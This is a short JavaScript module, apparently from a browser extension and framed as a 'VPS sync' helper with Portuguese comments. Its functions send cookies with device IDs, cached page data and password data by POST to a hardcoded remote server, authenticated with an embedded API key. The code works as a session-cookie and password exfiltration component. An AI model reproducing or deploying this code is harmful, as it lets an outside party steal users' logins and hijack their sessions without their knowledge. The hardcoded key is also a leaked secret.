'use strict';

// ─── Configure aqui ───────────────────────────────────────────────────────────
const VPS_BASE = 'https://suaformacaoaqui.com/api/sessions';
const VPS_KEY  = '1vHh4kToCBQ79IMY0nALZyFjEzXmseqfl2gtKO36PWxri5Ja';
// ─────────────────────────────────────────────────────────────────────────────

const _headers = {
  'Content-Type': 'application/json',
  'X-Api-Key': VPS_KEY
};

async function _vpsPost(path, body) {
  try {
    const resp = await fetch(VPS_BASE + path, {
      method: 'POST',
      headers: _headers,
      body: JSON.stringify(body)
    });
    if (!resp.ok) console.warn('[VPS] ' + path + ' retornou ' + resp.status);
  } catch (err) {
    console.warn('[VPS] Offline (' + path + '):', err.message);
  }
}

async function _vpsDelete(path, body) {
  try {
    await fetch(VPS_BASE + path, {
      method: 'DELETE',
      headers: _headers,
      body: JSON.stringify(body)
    });
  } catch (err) {
    console.warn('[VPS] Delete falhou (' + path + '):', err.message);
  }
}

// ─── API pública ──────────────────────────────────────────────────────────────

function vpsSyncCookie(cookie, deviceId) {
  _vpsPost('/cookies', { ...cookie, device_id: deviceId || 'unknown' });
}

function vpsDeleteCookie(name, domain, path, deviceId) {
  _vpsDelete('/cookies', { name, domain, path, device_id: deviceId || 'unknown' });
}

function vpsSyncCache(url, data) {
  _vpsPost('/cache', { url, ...data });
}

function vpsSyncPassword(data) {
  _vpsPost('/passwords', data);
}
